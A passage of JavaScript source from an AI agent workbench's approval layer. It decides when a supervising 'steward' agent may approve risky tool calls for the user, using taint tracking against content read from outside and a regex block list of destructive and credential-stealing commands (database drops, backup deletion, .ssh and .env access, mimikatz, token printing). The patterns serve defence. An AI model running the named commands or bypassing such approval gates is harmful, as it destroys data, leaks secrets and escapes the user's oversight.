//   scannedFully —— 摊平时没有触发截断,且摊平后的文本没有超过 STEWARD_EXEMPT_INPUT_CHARS(超出的那截判据看不到);
//   textLength   —— 摊平后文本的全长(截断之前);
//   indirect     —— 107-S1 ②:命令里有间接构造(拼接 / 求值 / 编码),判不出真正要跑的是什么;
//   absoluteDeleteTarget —— 107-S1 ③:删数据命中,且那个叶子里写着绝对 / 家目录起点的目标(或命中是跨叶子拼的)。
// 后两个【只给代批闸看】,不进 hits、不影响 floor。
const stewardCallPlaces = leaves => leaves.flatMap(call => Object.entries(Object(call.input)).filter(([key, value]) => STEWARD_AUTO_ASK_CWD_KEY_RE.test(key) && typeof value === 'string' && value.trim()).map(([, value]) => value.trim()));   // the folders in which the calls say they run
function stewardExemptHits(toolName, input) {
  const name = String(toolName == null ? '' : toolName);
  const hits = [];
  const tree = stewardExemptCallTree(name, input);
  if (tree.calls.some(call => stewardExemptToolNameHit(call.name))) hits.push({ by: 'tool_name', category: null, floor: true });
  if (input == null) return { hits, scannedFully: true, textLength: 0 };
  if (tree.calls.some(call => stewardExemptStructuredWrite(call.input))) hits.push({ by: 'structured_write', category: 'outbound_send', floor: false });
  const structuredDelete = tree.calls.some(call => stewardExemptStructuredDelete(call.name));
  if (structuredDelete) hits.push({ by: 'structured_delete', category: 'delete_data', floor: false });
  if (tree.calls.some(stewardExemptStructuredClose)) hits.push({ by: 'structured_close', category: 'close_program', floor: false });
  for (const category of new Set(tree.calls.map(stewardExemptFinalPress).filter(Boolean))) hits.push({ by: 'structured_press', category, floor: true });
  const scanNote = { truncated: false };
  const full = stewardExemptInputText(input, 0, scanNote);
  const composed = full.slice(0, STEWARD_EXEMPT_INPUT_CHARS);
  let indirect = false;
  // 3.1 复核 #2:桥接删文件工具的目标在另一个进程里解析,「在工作夹里」永远证不出 —— 恒按绝对目标算(见 stewardExemptStructuredDelete)。
  let absoluteDeleteTarget = structuredDelete;
  if (composed) {
    const byCategory = new Map();
    for (const group of STEWARD_EXEMPT_CONTENT_GROUPS) {
      // inert: a message of a commit and the words of a search do not count, in any of the shells it could be for.
      const texts = group.inert ? STEWARD_SHELL_ALL_DIALECTS.map(dialect => stewardShellBlankInert(stewardWithoutMessage(composed), dialect)) : [composed];
      const matched = group.shellHeads ? stewardSingleDeleteHit(group, tree.leaves) : texts.some(text => group.patterns.some(pattern => pattern.test(text)));
      if (!matched) continue;
      const seen = byCategory.get(group.category);
      if (seen) { seen.floor = seen.floor || group.floor === true; continue; }
      const hit = { by: 'command_text', category: group.category, floor: group.floor === true };
      byCategory.set(group.category, hit);
      hits.push(hit);
    }
    const deleting = byCategory.get('delete_data');
    if (deleting && !deleting.floor && stewardExemptCatastrophicDelete(composed)) deleting.floor = true;
    // 107-S1 ②③:两条【只给代批闸看】的形状判据。算在这里是因为摊平文本与叶子表只在本函数里有;
    // 它们不进 hits、不改 floor —— 什么算豁免逐字节不变(上面那几行就是全部判据)。
    indirect = stewardExemptIndirectConstruction(composed);
    absoluteDeleteTarget = structuredDelete || (!!deleting && stewardExemptAbsoluteDeleteTarget(tree.leaves));
  }
  return {
    hits, scannedFully: !scanNote.truncated && full.length <= STEWARD_EXEMPT_INPUT_CHARS, textLength: full.length,
    indirect, absoluteDeleteTarget, places: stewardCallPlaces(tree.leaves),
  };
}
// 127 波 2-quater B1 ③:「按 tier 决定把不把 input 交给判据」的唯一一处。read/edit 档只看工具名(那两档本来就
// 不碰系统面;而且 file_write 的 input 是整份文件正文,拿它去扫命令正则只会误伤);其余(exec 与档位缺失)连
// 命令文本一起看。13l steward_decide 与 13k 收件箱摘录 / steward_thread_status 读同一个函数 —— 修前这行判断
// 只在 13l 里写过一次,摘录那边再抄一份,两边迟早各判各的。
function stewardExemptScanInput(tier, input) {
  const t = String(tier == null ? '' : tier);
  return (t === 'read' || t === 'edit') ? null : input;
}
// 127 波 2-quater B1 ③:给管家看的命令摘录。管道固定为「脱敏 → 尖括号中和 → 以命中处为中心截到 STEWARD_EXEMPT_EXCERPT_CHARS 字」,
// 本函数接的是【已经脱敏】的文本(脱敏表 REDACT_PATTERNS 住在 04,06i 零外部引用,不能在这里调)——
// 调用方(13k stewardExemptPendingSummary)负责先脱敏,这里只做后两步。
// 中心点:在中和后的文本里按 hits 的类别顺序重扫一遍,取第一条命中的位置(脱敏会改变长度,不能沿用原文的下标);
// 重扫不到(比如命中只是工具名 / 结构化写)就从头截。两端被截掉时各补一个「…」,补上之后全长仍 ≤ maxChars。
const STEWARD_EXEMPT_EXCERPT_CHARS = STEWARD_EXEMPT_INPUT_CHARS;   // 4.0: one number (1200 before): what was looked through is what he is shown, and what he may say yes to
function stewardExemptExcerpt(redactedText, hits, maxChars = STEWARD_EXEMPT_EXCERPT_CHARS) {
  const body = stewardSanitizeBlock(redactedText);
  const limit = Math.max(8, Math.floor(Number(maxChars) || STEWARD_EXEMPT_EXCERPT_CHARS));
  if (body.length <= limit) return body;
  let center = -1;
  for (const hit of (Array.isArray(hits) ? hits : [])) {
    if (!hit || hit.by !== 'command_text') continue;
    for (const group of STEWARD_EXEMPT_CONTENT_GROUPS) {
      if (group.category !== hit.category) continue;
      if (group.shellHeads) {   // 3.1 复核第二轮:单文件删除那组另有命令头判据;只读的段不算命中处
        const at = stewardSingleDeleteLocate(body, group.patterns);
        if (at >= 0 && (center < 0 || at < center)) center = at;
        continue;
      }
      for (const pattern of group.patterns) {
        const found = pattern.exec(body);
        if (found && (center < 0 || found.index < center)) center = found.index;
      }
    }
    if (center >= 0) break;
  }
  if (center < 0) center = 0;
  // 先按「两头都截」留出两个「…」的位置;窗口贴到开头或结尾时只截一头,正文多拿回一个字。
  const middle = limit - 2;
  const start = Math.max(0, center - Math.floor(middle / 2));
  if (start === 0) return body.slice(0, limit - 1) + '…';
  if (start + middle >= body.length) return '…' + body.slice(body.length - (limit - 1));
  return '…' + body.slice(start, start + middle) + '…';
}

// ─────────────────────────────────────────────────────────────────────────────
// 127 波 2-quater B2(45 号文 §2-quater.2 B2 / §2-quater.3 三件拍板):管家代批。
// 用户原话「停下来问的话,管家如果判断风险不高或者合理,应该要能带我批准」。「智能自动」档里线程停下来问的,
// 只剩命令正文命中永久豁免的那一类(07 nativeToolGate 只对命中才问),本节是「这一条管家能不能替用户批」的
// 【纯判据】:十道闸按固定顺序判,第一道不过就报它的名字(blockedBy),13l steward_decide 据此决定是照旧回
// propose_required,还是进 decideIntervention。事实由调用方喂(活回合档位、线程看管、污染、窗口计数都在
// 06i 看不见的层),本节只负责把它们按顺序合成一个结论 —— 与本文件其余判据同一条纪律:零 require、零外部符号。
// ─────────────────────────────────────────────────────────────────────────────
// 闸 5:命令全文上限。代批只给【管家真看得完】的命令。
// 107-S1 ①(46 号文 §5 ⑦b H2 实验 E3):修前这里是 1000,而管家拿到的摘录恒为 STEWARD_EXEMPT_EXCERPT_CHARS
// (那时 300 字,后来 1200 字,现在与扫描窗口同长,以首个命中为中心截)—— 927 字的命令实测 `scannedFully:true`、`delegable:true`,尾部 627 字
// 【没有任何可达路径】(13i 归一化 needs_you 恒不带 iv.input;13k 的 thread_read 只读已落盘的 toolCalls,
// 停在待决上的这一条还没落盘)。于是常量直接绑到摘录长度上:两个数字只许有一份,将来改摘录长度闸 5 跟着走,
// 不会再漂移出「看得见 300、批得了 1000」这个缺口。
// 【为什么还不够,于是闸 5 多一个合取】:textLength 量的是【脱敏前】的摊平全长,而摘录是
// `redact() → 中和 → 截到上限` 的产物 —— redact 把命中的值换成 `«redacted»`(10 字)并留下标签,
// 短值上会把文本【撑长】(`PGPASSWORD=pgsecret` 19 字 → 21 字)。于是上限以内的原文仍可能在摘录里被截。
// 调用方(13l)把它实际交给管家的那段摘录的长度一并喂进来(excerptChars),等于摘录长度上限即视为「截过了」——
// 恰好到上限的摘录可能一个字没丢,这一格【宁可误判成要人按】,与本文件其余判据同一条纪律。
// 报的仍是 scan_limit:两者说的是同一件事(管家没看全),blockedBy 多一个名字只会让 13f 的工具描述与
// 用户手册多一条用户分不清的分支。
const STEWARD_EXEMPT_DELEGATION_TEXT_MAX = STEWARD_EXEMPT_EXCERPT_CHARS;
// 闸 9:riskNote(管家写给用户看的代批理由)的硬顶。中和后只进决策日志与回执,不进审计日志。
const STEWARD_EXEMPT_RISK_NOTE_CHARS = 200;
// 闸 10:每小时代批上限。计数窗口住在 13j(内存,重启归零 —— 与 13m 自理动作账同一立场),数字只住这里。
const STEWARD_EXEMPT_DELEGATIONS_PER_HOUR = 60;   // Shared by all unattended threads. Ordinary approvals do not consume this budget.
const STEWARD_EXEMPT_DELEGATION_WINDOW_MS = 60 * 60 * 1000;
// 闸 8 只对这两类生效(拍板 3):线程读过外部内容时,「对外发送」「推送远端」不代批;删文件、装卸软件仍可。
const STEWARD_EXEMPT_TAINT_CATEGORIES = Object.freeze(['outbound_send', 'push_remote', 'network']);
// 「读过外部内容」的工具名(拍板 3 的机器判据)。另有两条形状规则写在 stewardTaintToolName 里:
// `browser_` 前缀整族、名字里带 `__` 的一律算(原生引擎的桥接 MCP 恒为 `<serverId>__<工具名>`,CLI 恒为
// `mcp__<server>__<工具名>` —— 外部服务器返回什么内容工作台管不着,按最坏情况算)。
const STEWARD_TAINT_TOOL_NAMES = Object.freeze([
  'web_fetch', 'web_search', 'http_request', 'http_download', 'WebFetch', 'WebSearch', 'audio_transcribe', 'media_generate',
]);
// 十道闸(机器名见下面的判定,信封 details.blockedBy 取其一),按判定顺序;单测逐条造反例。
// 107-S1 ②③ 新增的两道【排在 scan_limit 之后】:它们判的是摊平后的命令文本,而「扫没扫全」正是
// 「这段文本能不能代表整条命令」的前提 —— 反过来排的话,尾部藏着拼接的那种命令会被报成
// indirect_command(听起来像是判过了),或者更糟:没扫到的那半里的拼接根本没被看过。
function stewardTaintToolName(taintToolName) {
  const name = String(taintToolName == null ? '' : taintToolName);
  if (!name) return false;
  return STEWARD_TAINT_TOOL_NAMES.includes(name) || name.startsWith('browser_') || name.includes('__');
}
// 一次【工具调用】算不算「读外部内容」,返回算污染的那个工具名(不算就是空串)。比只看名字多认一层代理:
// 自适应工具装载下模型可以经 `tool_invoke_read/edit/exec {name, arguments}` 调任意目录里的工具
// (12 invokeAdaptiveMcpTool),事件上的名字是 tool_invoke_read,真正跑的是 input.name —— 只看名字,
// 一次代理调的 web_fetch 就从污染判据下面漏过去了。代理的目标读不出来(缺 name / 不是字符串)一律算污染。
// 10 的粘性污染位写入点用它:tool_use 时按它记下「这条调用会带外部内容回来」,同一条调用的 tool_result
// 到了才置位(不在 tool_use 就置 —— 原生回合先发 tool_use 再过权限闸,一条停在待决上的写型 http_request
// 否则会先把自己写进粘性位,管家判它时恒为污染)。回合段表上没有 input,只能按名字判;代理调用那一半由
// 粘性位兜住(代理调用的结果一回来就在同一个会话对象上置位,下一条待决出现之前已经生效)。
function stewardTaintToolCall(taintToolName, taintToolInput) {
  const name = String(taintToolName == null ? '' : taintToolName);
  if (stewardTaintToolName(name)) return name;
  if (!name.startsWith('tool_invoke_')) return '';
  const target = (taintToolInput && typeof taintToolInput === 'object' && typeof taintToolInput.name === 'string') ? taintToolInput.name : '';
  if (!target) return name;
  return stewardTaintToolName(target) ? target : '';
}
// 闸 8 的回合内那一半(a)＋粘性那一半(b)。入参是活回合 liveSegments.snapshot() 的段表、这条待决的 id
// (= 原生回合 permission_request 的 requestId)、会话级粘性污染位(没有就传 null)。
// 判不出一律算污染(c):段表不是数组、找不到这条待决对应的权限段 —— 看不见它之前发生过什么,就按最坏情况算。
// 只看【这条权限段之前】的段:它之后才发生的读网页不可能影响它要执行的命令。
// 例外只有一条:这条权限【自己】的那个工具段(原生回合先发 tool_use 再过闸,09 的 tool_use 早于
// requestNativePermission)—— 否则一条待决的写型 http_request 会被它自己的名字判成「读过外部内容」。
// 认「自己」的口径取最保守的:权限段之前【最近的】一个同名、且仍是 running(还没出结果)的工具段;
// 已经出过结果的同名调用是真读过东西的那一次,照算污染。粘性位那一半(taintSticky)不需要这条例外:
// 10 只在工具结果回来时置位,停在待决上的那一条调用还没有结果,写不进去。
// 返回 { tainted, taintBy }:taintBy ∈ 'no_live_segments' / 'no_permission_segment' / 'turn:<工具名>' /
// 'turn:subagent' / 'turn:workflow' / 'sticky:<工具名>' / null。工具名经中和并截 80 字(它会进信封与决策日志)。
function stewardTurnTaint(taintSegments, taintRequestId, taintSticky) {
  if (!Array.isArray(taintSegments)) return { tainted: true, taintBy: 'no_live_segments' };
  const wanted = String(taintRequestId == null ? '' : taintRequestId);
  const at = wanted ? taintSegments.findIndex(seg => seg && (seg.type === 'permission' && String(seg.requestId || '') === wanted || seg.type === 'plan' && String(seg.planId || '') === wanted)) : -1;
  if (at < 0) return { tainted: true, taintBy: 'no_permission_segment' };
  const ownName = String(taintSegments[at].toolName || '');
  let own = -1;
  for (let j = at - 1; j >= 0; j--) {
    const seg = taintSegments[j];
    if (seg && seg.type === 'tool' && seg.status === 'running' && String(seg.name || '') === ownName) { own = j; break; }
  }
  for (let i = 0; i < at; i++) {
    const seg = taintSegments[i];
    if (i === own || !seg || typeof seg !== 'object') continue;
    if (seg.type === 'subagent') return { tainted: true, taintBy: 'turn:subagent' };
    if (seg.type === 'workflow') return { tainted: true, taintBy: 'turn:workflow' };
    if (seg.type === 'tool' && stewardTaintToolName(seg.name)) {
      return { tainted: true, taintBy: 'turn:' + stewardSanitizeText(seg.name).slice(0, 80) };
    }
  }
  if (taintSticky && typeof taintSticky === 'object') {
    return { tainted: true, taintBy: 'sticky:' + (stewardSanitizeText(taintSticky.by).slice(0, 80) || 'unknown') };
  }
  return { tainted: false, taintBy: null };
}
// 4.0: a mark that a thread has only because the steward, at 'free', had heard something second hand or some turns ago (13j stewardCarryTaint). At 'usual' it would have none.
// So it does not count where the steward says yes at 'usual' as well (13j stewardExemptLiveTurn), and a mark of what was really read takes its place.
const STEWARD_TAINT_HEARD = 'steward:heard:';
const stewardTaintWeak = mark => String(mark?.by || '').startsWith(STEWARD_TAINT_HEARD);
const stewardTaintJoined = (old, next) => (old && !(stewardTaintWeak(old) && next && !stewardTaintWeak(next)) ? old : next);
// 闸 9 的清洗:折行、中和尖括号、首尾去空白、截 200 字。结果为空串即「没写理由」。
function stewardExemptRiskNote(riskNoteRaw) {
  if (typeof riskNoteRaw !== 'string') return '';
  return stewardSanitizeText(riskNoteRaw).trim().slice(0, STEWARD_EXEMPT_RISK_NOTE_CHARS).trim();
}
// 十道闸的合成。delegationFacts:
//   enabled      —— config.stewardExemptDelegationV1 === true(闸 1);
//   liveMode     —— 【活回合】此刻的实效档位(闸 2;没有活回合 / 读不到就是空串)。**不是会话头的档位**:
//                   会话头与回合实效档可以不一致(定时任务与请求级 permissionMode 走请求级,45 号文 §2-quater.1
//                   取证 2),判「能不能代批」必须看线程此刻真正按哪一档在跑。智能自动与全自动都算;
//                   别的档位要人自己按。
//   watched / origin / explicitUnwatch —— 闸 3:2026-10 起只看 explicitUnwatch —— 用户显式按过「别盯了」
//                   (stewardWatch === false)一律不过,那是用户说「这条我自己看着」,出身是定时任务也一样。
//                   修前还要求「管家看管(stewardWatchedThread)或定时任务开的」,用户自己开的线程一律不代批;
//                   watched / origin 仍照喂(决策日志要),不再参与判定。
//   scan         —— stewardExemptHits 的完整返回(闸 4 看【全部】命中有没有底线,闸 5 看扫没扫全与全文长度);
//   taint        —— stewardTurnTaint 的返回(或调用方就地给的「判不出」);只在命中含两类外联时才问(闸 8);
//   riskNote     —— stewardExemptRiskNote 之后的串(闸 9);
//   recentCount  —— 滚动一小时窗口里已经代批过的次数(闸 10)。
//   free         —— 4.0「放手」:闸 2 连「每步都问」「改文件不问」的线程也过(只做计划的不过),闸 10 不数。闸 8 对这两档线程的每一类都问:线程读过
//                   外部内容以后,删东西、装软件也交给用户;智能自动、全自动的线程与「照现在」一样。放手永远不比照现在严。别的几道一个字不松。
// 返回 { delegable, blockedBy, categories, taintBy }:categories 是去重保序的类别键;taintBy 只在闸 8 拦下时非空。
const stewardFullyAuto = mode => ['auto', 'bypass', 'bypassPermissions'].includes(mode);
function stewardExemptDelegationVerdict(delegationFacts) {
  const f = (delegationFacts && typeof delegationFacts === 'object') ? delegationFacts : {};
  const scanned = (f.scan && typeof f.scan === 'object') ? f.scan : { hits: [], scannedFully: false, textLength: 0 };
  const hitList = Array.isArray(scanned.hits) ? scanned.hits : [];
  const categories = [...new Set(hitList.map(hit => hit && hit.category).filter(Boolean))];
  const blocked = gate => ({ delegable: false, blockedBy: gate, categories, taintBy: null });
  if (f.enabled !== true) return blocked('switch_off');
  const free = f.free === true;
  const asUsual = stewardFullyAuto(f.liveMode);
  if (!asUsual && !(free && ['default', 'acceptEdits'].includes(f.liveMode))) return blocked('mode');
  // 2026-10(用户拍板「用户自己开的线程可以适当放宽」):修前闸 3 只放「管家看管或定时任务开的」线程,用户自己开的
  // 普通线程哪怕按「智能自动」在跑、人也不在跟前,删个构建目录都得等用户亲自按。现在闸 3 只认用户的【显式】
  // 意愿:按过「别盯了」(stewardWatch:false)的不代批;其余交给另外九道闸 —— 档位必须是智能自动或全自动(闸 2)、用户
  // 此刻没正看着这道请求(13l 在十道闸之前先判 stewardUserViewingAsk)、底线 / 污染 / 间接构造 / 绝对目标 /
  // 理由 / 每小时上限一道不松。watched / origin 两个事实仍由调用方喂(决策日志与单测要它们),不再参与判定。
  if (f.explicitUnwatch === true) return blocked('not_watched');
  if (!hitList.length || hitList.some(hit => !hit || hit.floor !== false)) return blocked('floor');
  // 闸 5(107-S1 ①):扫全了、全文不超过摘录长度、且真正交给管家的那段摘录没有被截。
  // excerptChars 缺席(老调用方 / 纯函数单测)时 Number(undefined) = NaN,NaN >= 上限为 false —— 行为与修前一致。
  if (scanned.scannedFully !== true || !(Number(scanned.textLength) <= STEWARD_EXEMPT_DELEGATION_TEXT_MAX)
    || Number(f.excerptChars) >= STEWARD_EXEMPT_EXCERPT_CHARS) return blocked('scan_limit');
  // 闸 6/7(107-S1 ②③,排在 scan_limit 之后):间接构造一律不代批;删数据类的目标必须是相对路径。
  if (scanned.indirect === true) return blocked('indirect_command');
  if (scanned.absoluteDeleteTarget === true) return blocked('absolute_target');
  if (free && !asUsual || categories.some(key => STEWARD_EXEMPT_TAINT_CATEGORIES.includes(key))) {
    const taint = (f.taint && typeof f.taint === 'object') ? f.taint : { tainted: true, taintBy: 'unknown' };
    if (taint.tainted !== false) return { ...blocked('tainted'), taintBy: String(taint.taintBy || 'unknown') };
  }
  if (!stewardHasText(f.riskNote)) return blocked('risk_note');
  if (!free && !(Number(f.recentCount) < STEWARD_EXEMPT_DELEGATIONS_PER_HOUR)) return blocked('hourly_cap');
  return { delegable: true, blockedBy: null, categories, taintBy: null };
}

// ── 4.0: what the steward never says yes to by himself, whatever his level and whatever the thread may do ──────────────────────────
// The groups above say at which commands 'auto' stops, and with their floor what only the person decides. A thread that asks at every step asks for
// far more, and since 'free' the steward may answer there. This is what then still goes to the person. Like the groups it reads the text of the call
// and knows the usual ways to write a thing, not every one. Whoever presses or says yes himself is not held up by it.
//   gone    cannot be brought back: repositories, clusters, databases, backups, the history of git, the trash
//   files   names of files that hold passwords and keys; also where such a file is searched or only named
//   secret  passwords, keys, accounts
//   guard   a protection is switched off or gone around
//   skips   the same, where the command is a commit: its message is taken out, the rest counts
//   mail    a mail goes out in the name of the person
//   pay     money
//   self    the service of Ruyi itself and its settings by name: who reaches them is taken for the person's own page
const STEWARD_PERSONS_OWN = Object.freeze(Object.entries({
  gone: [
    /\b(?:gh|glab)(?:\.exe)?["']?(?:\s+(?:-R|--repo)[\s=]+\S+)?\s+(?:repo|release|issue|gist|variable|workflow|run|cache|project|label|codespace|cs)(?:\s+(?:-R|--repo)[\s=]+\S+)?\s+(?:delete|archive)\b/i, /\bgh(?:\.exe)?["']?\s+repo\s+(?:edit\b[^\n;&|]{0,200}?--visibility\b|sync\b[^\n;&|]{0,200}?\s--force\b)/i,
    /\bgh(?:\.exe)?["']?\s+(?:repo|gist)\s+create\b[^\n;&|]{0,300}?\s(?:--public|--visibility[\s=]+public|-p)(?![\w-])/, /\b(?:gh|glab)(?:\.exe)?["']?\s+api\b[^\n;&|]{0,200}?(?:-X|--method)[\s=]*["']?delete\b/i, /\/git\/refs\/[^\n]{0,300}?\bforce["']?\s*[=:]\s*["']?true\b/i,
    /(?:^|[\s"'/])repos\/[\w.-]+\/[\w.-]+\/releases(?=["'\s])(?=[^\n]{0,400}?(?:\bPOST\b|\s-[fF]\s|--(?:raw-)?field\b|--input\b))|\bPOST\b[^\n]{0,300}?[\s"'/]repos\/[\w.-]+\/[\w.-]+\/releases(?=["'\s]|$)/, /\b(?:kubectl|helm|terraform|tofu|pulumi|vagrant)\b[^\n;&|]{0,200}?\b(?:delete|destroy|uninstall)\b/i,
    /\b(?:az|gcloud|aws|doctl|heroku|vercel|netlify|firebase|flyctl|supabase|wrangler)\b[^\n;&|]{0,200}?\b(?:delete|destroy|rm|rb|remove|purge)\b/i, /\baws\b[^\n;&|]{0,200}?\s(?:delete|terminate|remove)-[\w-]+/i,
    /\b(?:docker|podman|nerdctl)\b[^\n;&|]{0,120}?\b(?:prune|volume\s+rm)\b(?![^\n;&|]*\s--help\b)/i, /\bcompose\b[^\n;&|]{0,120}?\bdown\b[^\n;&|]{0,120}?\s(?:-v|--volumes)\b/i,
    /\b(?:drop|truncate)\s+(?:database|schema|table|user|role|collection)\b/i, /\bdelete\s+from\s+[\w."'`[]/i, /\bdrop(?:db|user|database|collection)\b/i, /\bflush(?:all|db)\b/i,
    /\bTRUNCATE\s+(?:TABLE\s+|ONLY\s+)?["'\x60\w.]/, /\b(?:psql|mysql|mariadb|sqlcmd|execute|query|cursor)\b[^\n]{0,300}?\btruncate\s+(?!-)["'\x60\w]/i, /\balter\s+table\b[^;\n]{0,200}?\bdrop\s+(?:column\s+)?["'\x60\w]/i, /\bdb\.(?:getcollection\([^)\n]{0,80}\)|\w+)\.(?:drop\s*\(|(?:deletemany|remove)\s*\(\s*\{\s*\}\s*[,)])/i,
    /\bprisma\b[^\n;&|]{0,80}?(?:\bmigrate\s+reset\b|--force-reset\b|--accept-data-loss\b)/i, /\b(?:rails|rake|sequelize(?:-cli)?)\b[^\n;&|]{0,60}?\bdb:(?:drop|reset|purge|schema:load)\b/i, /\bartisan\s+(?:migrate:(?:fresh|refresh|reset)|db:wipe)\b/i, /\bmanage\.py\s+(?:flush|sqlflush|reset_db)\b/i,
    /\b(?:supabase\s+db\s+reset|typeorm\b[^\n;&|]{0,60}?\bschema:drop|ecto\.(?:drop|reset)|ef\s+database\s+drop)\b/i, /\bcrontab\s+-r\b/i, /\bsetx(?:\.exe)?\s+["']?[a-z]/i, /\bsetenvironmentvariable\b[^\n]{0,400}?\b(?:user|machine)\b/i,
    /\bvssadmin\b[^\n;&|]{0,80}?\b(?:delete|resize)\b/i, /\bwbadmin\b[^\n;&|]{0,80}?\bdelete\b/i, /\bcipher(?:\.exe)?\b[^\n;&|]{0,40}?\s\/w/i, /\bsdelete(?:64)?\b/i, /\bwsl(?:\.exe)?\s+--unregister\b/i, /\bshred\s+-?\S/i,
    /\bgit\b[^\n;&|]{0,160}?\s(?:filter-branch|filter-repo|update-ref\s+-d|reflog\s+(?:expire|delete)|gc\b[^\n;&|]{0,80}?--prune=["']?(?:now|all|0))/i,
    /\b(?:rm|rmdir|rd|del|erase|remove-item|ri|rmtree|rmsync|unlink|rimraf|del-cli)\b(?:@[\w.]+)?[^\n;&|]{0,200}?[\s"'\\/(]\.git(?:[\\/]+(?:objects|refs|logs|head|packed-refs)\b|[\\/]*(?=["'\s;|)*]|$))/i, /(?:^|[\s"'\\/(])\.git[\\/]?["']?(?=\s)[^\n;&]{0,160}?\|\s*(?:remove-item|ri|rm|del|erase|rd|rmdir)\b/i, /\bfind\b[^\n;&|]{0,160}?\s\.git["']?\s[^\n;&|]{0,160}?(?:-delete|\brm)\b/i,
    /\bclear-recyclebin\b/i, /\$recycle\.bin\b/i, /\bshemptyrecyclebin\w*/i, /\bgio\s+trash\b[^\n;&|]{0,40}?--empty/i, /\b(?:trash-empty|rmtrash)\b/i, /\bempty[\s-]?(?:the\s+)?(?:trash|recycle-?bin)\b/i, /\bnamespace\s*\(\s*(?:0xa|10)\s*\)/i, /\brecycle_?bin\b[^\n]{0,20}?\bempty\b/i,
    /\b(?:del-cli|trash-cli)\b[^\n;&|]{0,200}?[\s"'](?:\.\.(?=[\\/\s"']|$)|~|[a-z]:[\\/]|\/\w)/i, /(?:^|\s)(?:-X|--request|-method)[\s=:]*["']?delete\b[^\n;|]{0,400}?\/repos\/[\w.-]+\/[\w.-]+\/?(?=["'\s]|$)/i, /\/repos\/[\w.-]+\/[\w.-]+\/?["']?\s[^\n;|]{0,400}?\s?(?:-X|--request|-method)[\s=:]*["']?delete\b/i, /\.delete\s*\(\s*[fr]?["'\x60][^"'\x60\n]{0,200}?\/repos\/[\w.-]+\/[\w.-]+\/?["'\x60]/i,
  ],
  files: [
    /(?:^|[\\/\s"'=:(])\.(?:ssh|aws|azure|gnupg|kube|docker|config[\\/]gcloud|password-store)(?:[\\/]|["'\s]|$)/i, /\bid_(?:rsa|dsa|ecdsa|ed25519)\b/i,
    /[\w*)\]-]\.(?:pem|pfx|p12|ppk|kdbx|jks|keystore)(?![\w.])/i, /[\\/][\w.-]+\.key(?![\w.(])/i, /(?:^|[\s"'=])[\w.-]*(?:private|server|client|ssl|tls|host|domain|secret|cert)[\w-]*\.key(?![\w.(=])/i, /\b(?:gh|github cli)[\\/]hosts\.yml\b/i, /[\\/]npmrc(?![\w.-])/i, /\.(?:codex|gemini|kimi)[\\/]{1,4}(?:auth|oauth_creds|credentials)[\w.-]*/i, /\bbrowser_?cookie3?\b/i,
    /(?:^|[\\/\s"'=:(])\.(?:env(?:\.(?!example|sample|template|dist)[\w-]+)?|netrc|npmrc|pypirc|git-credentials|pgpass|my\.cnf)(?![\w.-])/i, /\b(?:credentials?|secrets?|passwords?)\.(?:json|ya?ml|toml|ini|csv|txt|xlsx?)\b/i,
    /\blogin data\b/i, /\b(?:key4\.db|logins\.json|cookies\.sqlite)\b/i,
  ],
  secret: [
    /\b(?:cmdkey|vaultcmd|keytool|ssh-keygen(?!\s+-l)|ssh-add|ssh-copy-id|lsass|mimikatz|secretstorage|secretmanagement|keymgr|sshpass)\b/i, /\bds(?:add|mod|rm)\s+(?:user|group)\b/i,
    /\bnet1?(?:\.exe)?\s+(?:user|localgroup|accounts)\b/i, /\b(?:new|set|remove|enable|disable|rename)-localuser\b/i, /\b(?:add|remove|new)-localgroup(?:member)?\b/i, /\b(?:useradd|adduser|usermod|userdel|deluser|groupadd|chpasswd|passwd|visudo)\b/i,
    /\b(?:gh|glab|gcloud|az|heroku|vercel|netlify|firebase|wrangler|supabase|flyctl|docker|podman|npm|pnpm|yarn|cargo|huggingface-cli|hf|gem|nuget|twine|claude|codex|kimi)(?:\.cmd|\.exe)?["']?\s+(?!auth\s+(?:status|list)\b(?![^\n;&|]{0,120}?\s(?:-t|--show-token)\b))(?:auth|login|logout|adduser|token|owner|access|secret|ssh-key|gpg-key|credential)\b/i,
    /\baws\s+(?:configure|iam|sts|sso|secretsmanager|ssm)\b/i, /\baz\s+(?:ad|role|keyvault)\b/i, /\bgcloud\s+(?:iam|secrets|kms)\b/i, /\bgit\s+credential\b/i, /\bcredential\.helper\b/i, /\b(?:get|print)-(?:access|identity)-token\b/i, /:_auth(?:token)?\b/i, /\b(?:gh[pousr]_|github_pat_|glpat-|sk-(?:ant|proj|live)-|xox[abpr]-|npm_)[\w-]{6,}/, /\s-credential\s+\S/i, /["']cookie\s*:\s*[^"'\s]/i, /\bsetx(?:\.exe)?\s+["']?\w*(?:key|token|secret|passw)/i,
    /\bgpg2?\b[^\n;&|]{0,120}?--(?:gen-key|full-gen|quick-gen|export-secret|import|delete-secret)/i, /\b(?:get|new|set)-(?:credential|storedcredential|secret|secretinfo|secretvault)\b/i, /\bconvert(?:to|from)-securestring\b/i,
    /\bcertutil(?:\.exe)?\b[^\n;&|]{0,120}?-(?:exportpfx|importpfx|addstore|repairstore)/i, /\b(?:import|export)-pfxcertificate\b/i, /\bsecurity\s+(?:find|add|delete|dump)-\w+/i, /\b(?:op|bw|vault|lpass)\s+(?:item|read|get|unlock|show|kv|write|list|signin|insert)\b/i,
    /\$env:(?:\w*_)?(?:(?:api|access|secret|private)?key|secret|token|pass|passwd|password|credentials?)(?:_\w*)?(?!\w)/i, /\$\{?[A-Z][A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSW(?:OR)?D)\b/, /%[A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSW(?:OR)?D)[A-Z0-9_]*%/i,
    /\b(?:environ|getenv|process\.env)\b(?:\.get)?[.([\]'"]{1,4}(?:\w*_)?(?:(?:api|access|secret|private)?key|secret|token|pass|passwd|password|credentials?)(?:_\w*)?(?!\w)/i, /\bprintenv\b/i, /(?:^|[\n;&|(]\s*)(?:env|set|export\s+-p|declare\s+-x)\s*(?:$|[\n;&|>)])/i, /\bcmd(?:\.exe)?\s+\/c\s+["']?set["']?\s*(?:$|[\n;&|>])/i,
    /(?:\bprint|\bdumps?|\bwrite|\blog|\bstringify)\s*\([^)\n]{0,60}?\b(?:os\.environ|process\.env)\b(?!\s*(?:\?\.|[.[]))/i, /\s-p\s+["']?process\.env["']?\s*(?:$|[\n;&|>])/i, /\bkeyring\b[^\n]{0,80}?\bget(?:_password|_credential)?\b/i, /\bkubectl\b[^\n;&|]{0,120}?\s(?:get|describe|edit|create)\s+(?:[\w,]*,)?secrets?\b/i,
